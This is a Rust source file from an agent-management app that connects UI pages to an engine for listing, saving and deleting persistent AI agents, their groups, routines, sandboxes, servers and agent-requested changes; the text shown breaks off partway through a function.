//! The person's persistent agents and their groups, for the agents pages:
//! the engine's `WatchAgents` as the shared value `roster`, and the changes
//! the pages make. (`agents.rs` is the harnesses: Claude Code, Codex.)

use std::{cell::RefCell, rc::Rc};

use serde_json::{Value as Json, json};
use zgx_script::{ScriptHost, Shared, Value};

use crate::auth::text;
use crate::engine::{self, lists::{WorkspaceWatch, valid_rows}, rpc::{Rpc, Watch}};
use crate::plugins::{json_value, value_json};

#[derive(Default)]
struct Roster {
    shared: RefCell<Vec<Shared>>,
    now: RefCell<Json>,
    watch: RefCell<Option<Rc<WorkspaceWatch>>>,
    /// The routines of the one agent a page has open: who it is, what the
    /// pages read, and the watch that keeps it.
    routines_of: RefCell<Option<String>>,
    routines_shared: RefCell<Vec<Shared>>,
    routines_watch: RefCell<Option<Watch>>,
    /// What agents asked to change about the agents, as this device's engine
    /// keeps it.
    requests_now: RefCell<Json>,
    requests_shared: RefCell<Vec<Shared>>,
    requests_watch: RefCell<Option<Watch>>,
    /// The sandbox machines this device's engine keeps for the agents at
    /// home on it.
    sandboxes_now: RefCell<Json>,
    sandboxes_shared: RefCell<Vec<Shared>>,
    sandboxes_watch: RefCell<Option<Watch>>,
}

thread_local! {
    static ROSTER: Rc<Roster> = Rc::new(Roster::default());
}

/// What the pages read: the engine's agents and groups, and whether they have
/// arrived yet.
fn shown(now: &Json) -> Json {
    let list = |key: &str| now.get(key).filter(|l| l.is_array()).cloned().unwrap_or_else(|| json!([]));
    json!({
        "state": if now.is_object() { "ready" } else { "loading" },
        "agents": list("agents"),
        "groups": list("groups"),
    })
}

/// A save's patch as the engine takes it. A script can't say "no value"
/// inside a table, so an empty text is how a page clears one of these.
pub(crate) fn patch_of(mut patch: Json, cleared_when_empty: &[&str]) -> Json {
    if !patch.is_object() {
        return json!({});
    }
    for key in cleared_when_empty {
        if patch[*key].as_str().is_some_and(|v| v.trim().is_empty()) {
            patch[*key] = Json::Null;
        }
    }
    patch
}

fn seconds(at: &Json) -> Json {
    at.as_str()
        .and_then(|at| chrono::DateTime::parse_from_rfc3339(at).ok())
        .map_or(Json::Null, |at| json!(at.timestamp()))
}

/// A routine as the pages read it: its moments as seconds, which a script
/// can put in words.
fn routine_shown(routine: &Json) -> Json {
    let mut shown = routine.clone();
    shown["next"] = seconds(&routine["nextRunAt"]);
    shown["last"] = seconds(&routine["lastRunAt"]);
    if routine["schedule"]["kind"] == "at" {
        shown["schedule"]["at"] = seconds(&routine["schedule"]["at"]);
    }
    shown
}

/// What the pages read of the open agent's routines. `routines` is what the
/// engine sent, `None` until it has; `failed` is why it never will.
fn routines_shown(agent: Option<&str>, routines: Option<&Json>, failed: Option<&str>) -> Json {
    let list: Vec<Json> = routines.and_then(Json::as_array).into_iter().flatten().map(routine_shown).collect();
    let state = match (agent, routines, failed) {
        (None, ..) => "idle",
        (_, _, Some(_)) => "failed",
        (_, Some(_), _) => "ready",
        _ => "loading",
    };
    json!({ "agent": agent, "state": state, "routines": list, "error": failed })
}

/// A routine as a page asks for it, as the engine takes it: the one moment
/// of a routine that fires once is seconds on the page.
fn routine_asked(mut routine: Json) -> Result<Json, String> {
    if routine["schedule"]["kind"] == "at" {
        let at = routine["schedule"]["at"].as_f64().ok_or("Pick the moment it fires")?;
        let at = chrono::DateTime::from_timestamp(at as i64, 0).ok_or("Pick the moment it fires")?;
        routine["schedule"]["at"] = json!(at.to_rfc3339());
    }
    for key in ["next", "last", "nextRunAt", "lastRunAt", "lastError", "createdAt"] {
        if let Some(object) = routine.as_object_mut() {
            object.remove(key);
        }
    }
    Ok(routine)
}

pub(crate) fn review_agent(id: &str) -> Option<Json> {
    ROSTER.with(|r| {
        let now = r.now.borrow();
        let mut matches = now["agents"].as_array()?.iter().filter(|a| a["id"] == id);
        let agent = matches.next()?;
        matches.next().is_none().then(|| agent.clone())
    })
}

/// A request to change agents as the pages read it: what kind of change it
/// is beside its other fields, and when it was asked in seconds.
pub(crate) fn request_shown(request: &Json) -> Json {
    let mut shown = request.clone();
    if let Some(object) = shown.as_object_mut() {
        object.insert("kind".into(), request["change"]["kind"].clone());
        object.insert("at".into(), request["at"].as_i64().map_or(Json::Null, |at| json!(at / 1000)));
        // Whose change it is, for one that changes an agent there already is.
        object.insert("targetId".into(), request["change"]["agentId"].clone());
        // The integration or MCP server a request for one more names, by its id.
        let reach = &request["change"]["integration"];
        let reach = if reach.is_string() { reach } else { &request["change"]["serverId"] };
        if reach.is_string() {
            object.insert("reach".into(), reach.clone());
        }
        if matches!(request["change"]["kind"].as_str(), Some("create" | "update")) {
            if let Some(lines) = patch_lines(request) {
                object.insert("lines".into(), Json::Array(lines));
            } else {
                // A newer change we can't describe can only be declined.
                object.insert("kind".into(), Json::Null);
            }
        }
        object.remove("change");
    }
    shown
}

// The engine's summary omits fields unchanged when the request was made.
// Approval writes the entire patch, even if the agent has changed since.
fn patch_lines(request: &Json) -> Option<Vec<Json>> {
    let patch = request["change"]["patch"].as_object()?;
    if patch.is_empty() || patch.keys().any(|key| !wavex_proto::AGENT_REQUEST_FIELDS.contains(&key.as_str())) {
        return None;
    }
    let mut lines = Vec::new();
    for field in wavex_proto::AGENT_REQUEST_FIELDS {
        let Some(value) = patch.get(field) else { continue };
        let text = if value.is_null() { "" } else { value.as_str()?.trim() };
        let mut line = json!({ "field": field, "value": text });
        if let Some(before) = request["lines"].as_array().into_iter().flatten()
            .find(|l| l["field"] == field).and_then(|l| l["before"].as_str())
        {
            line["before"] = Json::from(before);
        }
        lines.push(line);
    }
    Some(lines)
}

/// What the pages read of the requests: every one the engine still lists, in
/// the order they were asked.
fn requests_shown(now: &Json) -> Json {
    let list: Vec<Json> = now["requests"].as_array().into_iter().flatten().map(request_shown).collect();
    json!({ "requests": list })
}

/// What the pages read of this computer's sandboxes: each machine as the
/// engine keeps it, and why it can't run one when it can't. `known` is
/// whether the engine has said so yet: until then nothing is known of it,
/// which isn't the same as nothing standing in the way.
fn sandboxes_shown(now: &Json) -> Json {
    let list = now.get("sandboxes").filter(|l| l.is_array()).cloned().unwrap_or_else(|| json!([]));
    json!({ "known": now.is_object(), "unavailable": now.get("unavailable").and_then(Json::as_str), "sandboxes": list })
}

/// What a sandbox action asks of the engine: the machine and what to do
/// with it, sent on to the computer that keeps it when one is named.
fn sandbox_asked(device: &str, action: &str, home: &str) -> Json {
    let mut asked = json!({ "deviceId": device, "action": action });
    if !home.is_empty() {
        asked["targetDeviceId"] = json!(home);
    }
    asked
}

/// Another computer's sandboxes, as the pages read them. One that keeps
/// none says so, which is an answer here and no failure: with no machines
/// and why, or, from an older engine, by refusing. Its reason is worded
/// for itself ("this computer"), so the page says it in its own words.
fn sandboxes_elsewhere(reply: Result<Json, String>) -> Result<Json, String> {
    let none = || json!({ "known": true, "none": true, "sandboxes": [] });
    match reply {
        Ok(kept) if kept.get("unavailable").is_some_and(|why| !why.is_null()) => Ok(none()),
        Ok(kept) => Ok(sandboxes_shown(&kept)),
        Err(why) if why.contains("runs no sandboxes") => Ok(none()),
        Err(why) => Err(why),
    }
}

/// The voices an agent can be given, as every voice device knows them.
fn voices() -> Json {
    json!(wavex_proto::voice::DEFAULT_VOICES)
}

/// A moment the edge keeps in milliseconds, as the seconds a script counts in.
fn seconds_of(ms: &Json) -> Json {
    ms.as_i64().map_or(Json::Null, |ms| json!(ms / 1000))
}

/// One of the person's servers as the devices tab reads it: whether it has
/// signed in yet, and its moments in seconds.
fn server_shown(server: &Json) -> Json {
    let mut shown = json!({
        "deviceId": server["deviceId"],
        "enrolled": server["enrolled"].as_bool().unwrap_or(false),
        "created": seconds_of(&server["createdAt"]),
    });
    if let Some(name) = server["name"].as_str().filter(|name| !name.trim().is_empty()) {
        shown["name"] = json!(name);
    }
    shown
}

/// The servers the engine listed, for the devices tab.
fn servers_shown(reply: &Json) -> Json {
    Json::Array(reply["servers"].as_array().into_iter().flatten().map(server_shown).collect())
}

/// A server just added: the code the person types on it, and the second
/// that code runs out.
fn added_server_shown(reply: &Json) -> Json {
    let mut shown = server_shown(reply);
    shown["code"] = reply["code"].clone();
    shown["expires"] = seconds_of(&reply["expiresAt"]);
    shown
}

/// A list a page sends, as the engine takes it. An empty table has no
/// shape of its own in a script, so one that arrives as an empty object is
/// an empty list.
pub(crate) fn lists(mut patch: Json, keys: &[&str]) -> Json {
    for key in keys {
        if patch.get(*key).and_then(Json::as_object).is_some_and(|list| list.is_empty()) {
            patch[*key] = json!([]);
        }
    }
    patch
}

/// What a device says of itself, as the devices tab reads it: its memory,
/// the disk its home folder is on (or Wavex's data), and its cores. Sizes
/// are bytes; what it didn't say is left out.
fn stats_shown(reply: &Json) -> Json {
    let storage = &reply["storage"];
    let disk = if storage["home"].is_object() { &storage["home"] } else { &storage["wavexData"] };
    let mut shown = serde_json::Map::new();
    for (key, value) in [
        ("memoryTotal", &reply["memory"]["totalBytes"]),
        ("memoryFree", &reply["memory"]["availableBytes"]),
        ("diskTotal", &disk["totalBytes"]),
        ("diskFree", &disk["availableBytes"]),
        ("cores", &reply["cpu"]["logicalCores"]),
    ] {
        if let Some(n) = value.as_u64() {
            shown.insert(key.to_owned(), json!(n));
        }
    }
    Json::Object(shown)
}

/// A list that limits nothing when there is none: a page says `"all"` to
/// take the limit away, which the engine takes as the field cleared.
fn unlimited(mut patch: Json, keys: &[&str]) -> Json {
    for key in keys {
        if patch.get(*key).and_then(Json::as_str) == Some("all") {
            patch[*key] = Json::Null;
        }
    }
    patch
}

const AGENT_CLEARED: [&str; 4] = ["role", "groupId", "voice", "config"];
const AGENT_LISTS: [&str; 2] = ["allowedIntegrations", "allowedServers"];
const AGENT_UNLIMITED: [&str; 1] = ["allowedServers"];
const GROUP_CLEARED: [&str; 3] = ["hue", "leadAgentId", "orderKey"];

impl Roster {
    fn value(&self) -> Value {
        json_value(&shown(&self.now.borrow()))
    }

    fn heard(&self, item: Json) -> bool {
        // An older engine can omit groups. Only a complete agents array
        // (including an explicitly empty one) replaces the current roster.
        if !item["error"].is_null() || !item["err"].is_null()
            || item.get("state").is_some_and(|state| state != "ready")
            || !valid_rows(&item["agents"], "id")
            || item.get("groups").is_some_and(|groups| !valid_rows(groups, "id"))
        {
            return false;
        }
        if *self.now.borrow() == item {
            return true;
        }
        *self.now.borrow_mut() = item;
        let value = self.value();
        for shared in self.shared.borrow().iter() {
            shared.set(value.clone());
        }
        true
    }
}

impl Roster {
    fn heard_sandboxes(&self, item: Json) {
        if *self.sandboxes_now.borrow() == item {
            return;
        }
        *self.sandboxes_now.borrow_mut() = item;
        let value = json_value(&sandboxes_shown(&self.sandboxes_now.borrow()));
        for shared in self.sandboxes_shared.borrow().iter() {
            shared.set(value.clone());
        }
    }

    fn heard_requests(&self, item: Json) {
        if *self.requests_now.borrow() == item {
            return;
        }
        *self.requests_now.borrow_mut() = item;
        let value = json_value(&requests_shown(&self.requests_now.borrow()));
        for shared in self.requests_shared.borrow().iter() {
            shared.set(value.clone());
        }
    }

    fn publish_routines(&self, shown: Json) {
        let value = json_value(&shown);
        for shared in self.routines_shared.borrow().iter() {
            shared.set(value.clone());
        }
    }

    /// Follows the routines of `agent` on the device that keeps them.
    fn follow_routines(self: &Rc<Self>, rpc: &Rpc, agent: String) {
        self.publish_routines(routines_shown(Some(&agent), None, None));
        let (heard, ended) = (Rc::downgrade(self), Rc::downgrade(self));
        let (watched, lost) = (agent.clone(), agent.clone());
        let watch = rpc.watch_ending(
            "WatchRoutines",
            json!({ "agentId": agent }),
            move |item| {
                if let Some(roster) = heard.upgrade()
                    && roster.routines_of.borrow().as_deref() == Some(watched.as_str())
                {
                    roster.publish_routines(routines_shown(Some(&watched), Some(&item), None));
                }
            },
            move |why| {
                if let Some(roster) = ended.upgrade()
                    && roster.routines_of.borrow().as_deref() == Some(lost.as_str())
                    && !why.is_empty()
                {
                    roster.publish_routines(routines_shown(Some(&lost), None, Some(&why)));
                }
            },
        );
        *self.routines_watch.borrow_mut() = Some(watch);
    }
}

async fn mutate(params: Json) -> Result<Json, String> {
    engine::get().call("Mutate", params).await
}

fn id_of(args: &Value, key: &str) -> String {
    args.field(key).map(text).unwrap_or_default()
}

// Only private Cloud agents target their home. Ordinary agent changes are
// still local, even when their patch names a different home computer.
fn at_home(args: &Value, mut change: Json) -> Json {
    let home = id_of(args, "home");
    if !home.is_empty() {
        change["targetDeviceId"] = Json::from(home);
    }
    change
}

fn cloud_machine_id(device: &str) -> bool {
    device.strip_prefix(wavex_proto::CLOUD_AGENT_DEVICE_PREFIX).is_some_and(|id| {
        id.len() == 36 && id.bytes().enumerate().all(|(i, b)| match i {
            8 | 13 | 18 | 23 => b == b'-',
            14 => b == b'4',
            19 => matches!(b, b'8' | b'9' | b'a' | b'b'),
            _ => b.is_ascii_digit() || matches!(b, b'a'..=b'f'),
        })
    })
}

fn agent_actions<F>(host: &ScriptHost, call: impl Fn(&'static str, Json) -> F + Clone + 'static)
where
    F: Future<Output = Result<Json, String>> + 'static,
{
    // The usual Cloud settings action can enable Cloud. Looking at where
    // an agent could run must be strictly read-only.
    let status = call.clone();
    host.async_action("roster.cloud_status", move |_| {
        let status = status.clone();
        async move { Ok(crate::cloud::status_value(&status("CloudStatus", json!({})).await?)) }
    });
    let list = call.clone();
    host.async_action("roster.cloud_sessions", move |args| {
        let list = list.clone();
        let home = id_of(&args, "home");
        async move {
            let reply = list("ListCloudAgentSessions", json!({ "targetDeviceId": home })).await?;
            if reply["available"] == true {
                let mut agents = std::collections::HashSet::new();
                let mut devices = std::collections::HashSet::new();
                if !reply["unavailable"].is_null() || !reply["sessions"].as_array().is_some_and(|rows| rows.iter().all(|s| {
                    s["agentId"].as_str().is_some_and(|id| wavex_proto::valid_agent_id(id) && agents.insert(id))
                        && s["deviceId"].as_str().is_some_and(|id| cloud_machine_id(id) && devices.insert(id))
                        && s.get("reach").is_none_or(|r| r == "isolated")
                })) {
                    return Ok(json_value(&json!({"available": false, "sessions": []})));
                }
            }
            Ok(json_value(&reply))
        }
    });
    let act = call.clone();
    host.async_action("roster.cloud_action", move |args| {
        let allowed = crate::plugins::preview::refuse("roster.cloud_action");
        let act = act.clone();
        let device = id_of(&args, "expectedDeviceId");
        let mut params = json!({
            "targetDeviceId": id_of(&args, "home"),
            "agentId": id_of(&args, "id"),
            "action": id_of(&args, "action"),
        });
        async move {
            allowed?;
            match params["action"].as_str() {
                Some("setup") if device.is_empty() => {}
                Some("wake" | "sleep" | "retry" | "fresh") if cloud_machine_id(&device) => {
                    params["expectedDeviceId"] = json!(device);
                }
                _ => return Err("Invalid Cloud machine".into()),
            }
            let reply = act("CloudAgentAction", params).await?;
            if !reply["deviceId"].as_str().is_some_and(cloud_machine_id)
                || (!device.is_empty() && reply["deviceId"] != device)
            {
                return Err("Invalid Cloud machine".into());
            }
            Ok(json_value(&reply))
        }
    });

    let save = call.clone();
    host.async_action("roster.save", move |args| {
        let allowed = crate::plugins::preview::refuse("roster.save");
        let save = save.clone();
        let id = Some(id_of(&args, "id")).filter(|id| !id.is_empty()).unwrap_or_else(crate::sessions::new_id);
        let patch = patch_of(args.field("agent").map(|a| value_json(&a)).unwrap_or(Json::Null), &AGENT_CLEARED);
        let patch = unlimited(lists(patch, &AGENT_LISTS), &AGENT_UNLIMITED);
        let params = at_home(&args, json!({ "op": "saveAgent", "agentId": id, "agent": patch }));
        async move {
            allowed?;
            let reply = save("Mutate", params).await?;
            Ok(json_value(&reply["agent"]))
        }
    });

    let archive = call.clone();
    host.async_action("roster.set_archived", move |args| {
        let allowed = crate::plugins::preview::refuse("roster.set_archived");
        let archive = archive.clone();
        let archived = args.field("archived").is_some_and(|v| v.truthy());
        let params = at_home(&args, json!({ "op": "setAgentArchived", "agentId": id_of(&args, "id"), "archived": archived }));
        async move {
            allowed?;
            archive("Mutate", params).await.map(|_| Value::Nil)
        }
    });

    host.async_action("roster.delete", move |args| {
        let allowed = crate::plugins::preview::refuse("roster.delete");
        let delete = call.clone();
        let params = at_home(&args, json!({ "op": "deleteAgent", "agentId": id_of(&args, "id") }));
        async move {
            allowed?;
            delete("Mutate", params).await.map(|_| Value::Nil)
        }
    });
}

pub fn install(host: &ScriptHost) {
    let roster = ROSTER.with(Rc::clone);
    roster.shared.borrow_mut().push(host.shared("roster", roster.value()));
    if roster.shared.borrow().len() == 1 {
        let weak = Rc::downgrade(&roster);
        engine::get().on_connect(move |rpc| {
            let Some(roster) = weak.upgrade() else { return };
            let heard = Rc::downgrade(&roster);
            let watch = WorkspaceWatch::start(rpc, "WatchAgents", json!({}), move |item| {
                heard.upgrade().is_some_and(|roster| roster.heard(item))
            });
            *roster.watch.borrow_mut() = Some(watch);
            // An engine from before requests answers with an error and no
            // item: the pages then show none.
            let asked = Rc::downgrade(&roster);
            let requests = rpc.watch("WatchAgentRequests", json!({}), move |item| {
                if let Some(roster) = asked.upgrade() {
                    roster.heard_requests(item);
                }
            });
            *roster.requests_watch.borrow_mut() = Some(requests);
            let kept = Rc::downgrade(&roster);
            let sandboxes = rpc.watch("WatchSandboxes", json!({}), move |item| {
                if let Some(roster) = kept.upgrade() {
                    roster.heard_sandboxes(item);
                }
            });
            *roster.sandboxes_watch.borrow_mut() = Some(sandboxes);
            // A new connection takes up the open agent's routines again.
            let open = roster.routines_of.borrow().clone();
            if let Some(agent) = open {
                roster.follow_routines(rpc, agent);
            }
        });
    }

    roster.routines_shared.borrow_mut().push(host.shared(
        "roster.routines",
        json_value(&routines_shown(roster.routines_of.borrow().as_deref(), None, None)),
    ));
    roster
        .requests_shared
        .borrow_mut()
        .push(host.shared("roster.requests", json_value(&requests_shown(&roster.requests_now.borrow()))));
    // How a device is doing right now. This device's engine asks the
    // other one; reading changes nothing, so a preview may ask too.
    host.async_action("roster.device_stats", |args| {
        let device = id_of(&args, "device");
        async move {
            let reply = engine::get().call("DeviceStats", json!({ "targetDeviceId": device })).await?;
            Ok(json_value(&stats_shown(&reply)))
        }
    });

    roster
        .sandboxes_shared
        .borrow_mut()
        .push(host.shared("roster.sandboxes", json_value(&sandboxes_shown(&roster.sandboxes_now.borrow()))));
    host.shared("roster.voices", json_value(&voices()));
    host.async_action("roster.sandbox_action", |args| {
        let allowed = crate::plugins::preview::refuse("roster.sandbox_action");
        let asked = sandbox_asked(&id_of(&args, "device"), &id_of(&args, "action"), &id_of(&args, "home"));
        async move {
            allowed?;
            let reply = engine::get().call("SandboxAction", asked).await?;
            Ok(json_value(&reply["sandbox"]))
        }
    });
    // The machines another computer keeps for the agents at home on it:
    // this device's engine asks that one. Reading changes nothing.
    host.async_action("roster.sandboxes_on", |args| {
        let device = id_of(&args, "device");
        async move {
            let reply = engine::get().call("ListSandboxes", json!({ "targetDeviceId": device })).await.map_err(|e| e.to_string());
            sandboxes_elsewhere(reply).map(|shown| json_value(&shown))
        }
    });

    // The person's own servers, as the edge keeps them. Reading changes
    // nothing, so a preview may ask too.
    host.async_action("roster.servers", |_| async move {
        let reply = engine::get().call("ListServers", json!({})).await?;
        Ok(json_value(&servers_shown(&reply)))
    });
    host.async_action("roster.add_server", |args| {
        let allowed = crate::plugins::preview::refuse("roster.add_server");
        let name = Some(id_of(&args, "name").trim().to_owned()).filter(|name| !name.is_empty());
        async move {
            allowed?;
            let reply = engine::get().call("AddServer", json!({ "name": name })).await?;
            Ok(json_value(&added_server_shown(&reply)))
        }
    });
    host.async_action("roster.remove_server", |args| {
        let allowed = crate::plugins::preview::refuse("roster.remove_server");
        let device = id_of(&args, "device");
        async move {
            allowed?;
            engine::get().call("RemoveServer", json!({ "deviceId": device })).await.map(|_| Value::Nil)
        }
    });

    let me = roster.clone();
    host.action("roster.watch_routines", move |args| {
        let mut agent = Some(id_of(&args, "agent")).filter(|agent| !agent.is_empty());
        // A page that is leaving stops only its own agent's: the page that
        // follows it may have asked for another's already.
        if args.field("stop").is_some_and(|stop| stop.truthy()) {
            if *me.routines_of.borrow() != agent {
                return;
            }
            agent = None;
        }
        if *me.routines_of.borrow() == agent && (agent.is_none() || me.routines_watch.borrow().is_some()) {
            return;
        }
        *me.routines_watch.borrow_mut() = None;
        *me.routines_of.borrow_mut() = agent.clone();
        match (agent, engine::get().current()) {
            (Some(agent), Some(rpc)) => me.follow_routines(&rpc, agent),
            (agent, _) => me.publish_routines(routines_shown(agent.as_deref(), None, None)),
        }
    });

    host.async_action("roster.save_routine", |args| {
        let allowed = crate::plugins::preview::refuse("roster.save_routine");
        let routine = routine_asked(args.field("routine").map(|r| value_json(&r)).unwrap_or(Json::Null));
        async move {
            allowed?;
            let reply = engine::get().call("SaveRoutine", json!({ "routine": routine? })).await?;
            Ok(json_value(&routine_shown(&reply["routine"])))
        }
    });

    host.async_action("roster.delete_routine", |args| {
        let allowed = crate::plugins::preview::refuse("roster.delete_routine");
        let (agent, id) = (id_of(&args, "agent"), id_of(&args, "id"));
        async move {
            allowed?;
            engine::get().call("DeleteRoutine", json!({ "agentId": agent, "id": id })).await.map(|_| Value::Nil)
        }
    });

    // One agent's routines once, for the overview of every agent's (screens/agents/routines `Overview`):
    // the watch above follows only the agent a page has open.
    host.async_action("roster.list_routines", |args| {
        let agent = id_of(&args, "agent");
        async move {
            if agent.is_empty() {
                return Err("no agent".into());
            }
            let reply = engine::get().call("ListRoutines", json!({ "agentId": agent })).await?;
            let list: Vec<Json> = reply.as_array().or_else(|| reply["routines"].as_array()).into_iter().flatten().map(routine_shown).collect();
            Ok(json_value(&Json::Array(list)))
        }
    });

    host.async_action("roster.run_routine", |args| {
        let allowed = crate::plugins::preview::refuse("roster.run_routine");
        let (agent, id) = (id_of(&args, "agent"), id_of(&args, "id"));
        async move {
            allowed?;
            engine::get().call("RunRoutine", json!({ "agentId": agent, "id": id })).await.map(|_| Value::Nil)
        }
    });

    agent_actions(host, |method, params| async move { engine::get().call(method, params).await });

    // The person puts an agent's main chat away and the agent carries on
    // in a new one, begun with a note of where the old one is. The
    // engine routes it to the agent's home computer, and its refusal (a
    // turn that runs there, messages that wait) is passed on word for word.
    host.async_action("roster.archive_and_continue", |args| {
        let allowed = crate::plugins::preview::refuse("roster.archive_and_continue");
        let id = id_of(&args, "id");
        async move {
            allowed?;
            let reply = engine::get().call("ArchiveAndContinueMainChat", json!({ "agentId": id })).await?;
            Ok(json_value(&json!({ "mainChatId": reply["mainChatId"], "previousChatId": reply["previousChatId"] })))
        }
    });

    host.async_action("roster.save_group", |args| {
        let allowed = crate::plugins::preview::refuse("roster.save_group");
        let id = Some(id_of(&args, "id")).filter(|id| !id.is_empty()).unwrap_or_else(crate::sessions::new_id);
        let patch = patch_of(args.field("group").map(|g| value_json(&g)).unwrap_or(Json::Null), &GROUP_CLEARED);
        async move {
            allowed?;
            mutate(json!({ "op": "saveAgentGroup", "groupId": id, "group": patch })).await?;
            Ok(Value::from(id.as_str()))
        }
    });

    host.async_action("roster.delete_group", |args| {
        let allowed = crate::plugins::preview::refuse("roster.delete_group");
        let id = id_of(&args, "id");
        async move {
            allowed?;
            mutate(json!({ "op": "deleteAgentGroup", "groupId": id })).await.map(|_| Value::Nil)
        }
    });

    // A task is a chat of its own on the agent's machine: the page opens it,
    // and what the person writes there is the task.
    host.async_action("roster.create_task", |args| {
        let allowed = crate::plugins::preview::refuse("roster.create_task");
        let agent = id_of(&args, "agent");
        let title = Some(id_of(&args, "title")).filter(|t| !t.trim().is_empty());
        let chat = crate::sessions::new_id();
        async move {
            allowed?;
            let mut params = json!({ "op": "createAgentTask", "agentId": agent, "chatId": chat });
            if let Some(title) = title {
                params["title"] = Json::from(title);
            }
            let reply = mutate(params).await?;
            crate::chat::made(&json!({ "chatId": chat, "deviceId": reply["deviceId"], "cwd": reply["cwd"] }));
            Ok(Value::from(chat.as_str()))
        }
    });

    host.async_action("roster.set_task", |args| {
        let allowed = crate::plugins::preview::refuse("roster.set_task");
        let chat = id_of(&args, "chat");
        let lane = Some(id_of(&args, "lane")).filter(|l| !l.is_empty());
        let rank = Some(id_of(&args, "rank")).filter(|r| !r.is_empty());
        async move {
            allowed?;
            mutate(json!({ "op": "setChatTask", "chatId": chat, "lane": lane, "rank": rank })).await.map(|_| Value::Nil)
        }
    });

    // Puts away what a chat's agent said it needs the person for, without
    // writing to the chat.
    host.async_action("roster.put_away", |args| {
        let allowed = crate::plugins::preview::refuse("roster.put_away");
        let chat = id_of(&args, "chat");
        async move {
            allowed?;
            mutate(json!({ "op": "setChatNeeds", "chatId": chat })).await.map(|_| Value::Nil)
        }
    });

    install_routine_runs(host);
}

/// A moment as seconds: the engine says RFC 3339, an older one milliseconds.
fn moment(at: &Json) -> Json {
    match at {
        Json::Number(n) => n.as_f64().map_or(Json::Null, |n| json!(if n > 1e12 { (n / 1000.0).floor() } else { n.floor() } as i64)),
        at => seconds(at),
    }
}

/// A routine's run as its history reads it: moments as seconds.
pub(crate) fn run_shown(run: &Json) -> Json {
    let mut shown = run.clone();
    shown["at"] = moment(&run["at"]);
    shown["endedAt"] = moment(&run["endedAt"]);
    shown
}

/// The runs in a reply, newest first: a list, or `{ runs }`.
pub(crate) fn runs_of(reply: &Json) -> Vec<Json> {
    let mut runs: Vec<Json> = reply
        .as_array()
        .or_else(|| reply["runs"].as_array())
        .into_iter()
        .flatten()
        .filter(|r| r.is_object() && r["id"].is_string())
        .map(run_shown)
        .collect();
    runs.sort_by(|a, b| b["at"].as_i64().cmp(&a["at"].as_i64()));
    runs
}

/// What a watch of runs sends, on what the page shows: a whole list takes
/// its place, one run takes the place of its earlier self. The last 50.
pub(crate) fn runs_merged(now: &[Json], item: &Json) -> Vec<Json> {
    if item.is_array() || item["runs"].is_array() {
        return runs_of(item);
    }
    if !item.is_object() || !item["id"].is_string() {
        return now.to_vec();
    }
    let run = run_shown(item);
    let mut out: Vec<Json> = now.iter().filter(|r| r["id"] != run["id"]).cloned().collect();
    out.push(run);
    out.sort_by(|a, b| b["at"].as_i64().cmp(&a["at"].as_i64()));
    out.truncate(50);
    out
}

/// What the check of a trigger says, as the editor reads it.
pub(crate) fn check_shown(reply: &Json) -> Json {
    const PROBLEMS: [&str; 4] = ["noAccess", "notFound", "noGh", "signedOut"];
    let problem = reply["problem"].as_str().filter(|p| PROBLEMS.contains(p));
    json!({
        "ok": reply["ok"].as_bool().unwrap_or(false) && problem.is_none(),
        "problem": problem,
        "recent": reply["recent"].as_u64(),
    })
}

/// The one routine whose history is open, and its runs as they arrive.
#[derive(Default)]
struct RunsFollow {
    target: Option<(String, String)>,
    runs: Vec<Json>,
    watch: Option<Watch>,
}

fn runs_value(routine: Option<&str>, state: &str, runs: &[Json], error: Option<&str>) -> Value {
    json_value(&json!({ "routine": routine, "state": state, "runs": runs, "error": error }))
}

fn follow_runs(follow: &Rc<RefCell<RunsFollow>>, shared: &Rc<Shared>, rpc: &Rpc) {
    let Some(target) = follow.borrow().target.clone() else { return };
    let (heard, ended) = (Rc::downgrade(follow), Rc::downgrade(follow));
    let (to, to_end) = (shared.clone(), shared.clone());
    let (watched, lost) = (target.clone(), target.clone());
    let watch = rpc.watch_ending(
        "WatchRoutineRuns",
        json!({ "agentId": target.0, "routineId": target.1 }),
        move |item| {
            let Some(follow) = heard.upgrade() else { return };
            let mut f = follow.borrow_mut();
            if f.target.as_ref() != Some(&watched) {
                return;
            }
            f.runs = runs_merged(&f.runs, &item);
            to.set(runs_value(Some(&watched.1), "ready", &f.runs, None));
        },
        move |why| {
            let Some(follow) = ended.upgrade() else { return };
            let f = follow.borrow();
            if f.target.as_ref() == Some(&lost) && !why.is_empty() && f.runs.is_empty() {
                to_end.set(runs_value(Some(&lost.1), "failed", &[], Some(&why)));
            }
        },
    );
    follow.borrow_mut().watch = Some(watch);
}

/// The history of routines and the check of a trigger before it is saved
/// (target/polish/VERTRAG-ROUTINEN.md, part A). Both only read.
fn install_routine_runs(host: &ScriptHost) {
    host.async_action("routines.check_trigger", |args| {
        let agent = id_of(&args, "agent");
        let trigger = args.field("trigger").map(value_json).unwrap_or(Json::Null);
        async move {
            if !trigger.is_object() {
                return Err("Say what on GitHub starts it".into());
            }
            let reply = engine::get().call("CheckRoutineTrigger", json!({ "agentId": agent, "trigger": trigger })).await?;
            Ok(json_value(&check_shown(&reply)))
        }
    });
    // Older runs than those shown, `before` the oldest's moment in seconds.
    host.async_action("routines.runs", |args| {
        let agent = id_of(&args, "agent");
        let routine = id_of(&args, "routine");
        let before = args.field("before").and_then(|b| b.as_f64());
        let limit = args.field("limit").and_then(|l| l.as_f64()).map_or(50, |l| (l as u64).clamp(1, 50));
        async move {
            if routine.is_empty() {
                return Err("no routine".into());
            }
            let mut params = json!({ "agentId": agent, "routineId": routine, "limit": limit });
            if let Some(before) = before.and_then(|b| chrono::DateTime::from_timestamp(b as i64, 0)) {
                params["before"] = json!(before.to_rfc3339());
            }
            let reply = engine::get().call("ListRoutineRuns", params).await?;
            Ok(json_value(&json!(runs_of(&reply))))
        }
    });
    let shared = Rc::new(host.shared("routines.runs", runs_value(None, "idle", &[], None)));
    let follow = Rc::new(RefCell::new(RunsFollow::default()));
    {
        let (follow, shared) = (Rc::downgrade(&follow), Rc::downgrade(&shared));
        engine::get().on_connect(move |rpc| {
            if let (Some(follow), Some(shared)) = (follow.upgrade(), shared.upgrade()) {
                follow.borrow_mut().watch = None;
                follow_runs(&follow, &shared, rpc);
            }
        });
    }
    host.action("routines.watch_runs", move |args| {
        let mut target = Some((id_of(&args, "agent"), id_of(&args, "routine"))).filter(|(_, r)| !r.is_empty());
        // A history that closes stops only its own routine's: the next may have asked already.
        if args.field("stop").is_some_and(|stop| stop.truthy()) {
            if follow.borrow().target != target {
                return;
            }
            target = None;
        }
        {
            let mut f = follow.borrow_mut();
            if f.target == target && (target.is_none() || f.watch.is_some()) {
                return;
            }
            f.watch = None;
            f.runs.clear();
            f.target = target.clone();
        }
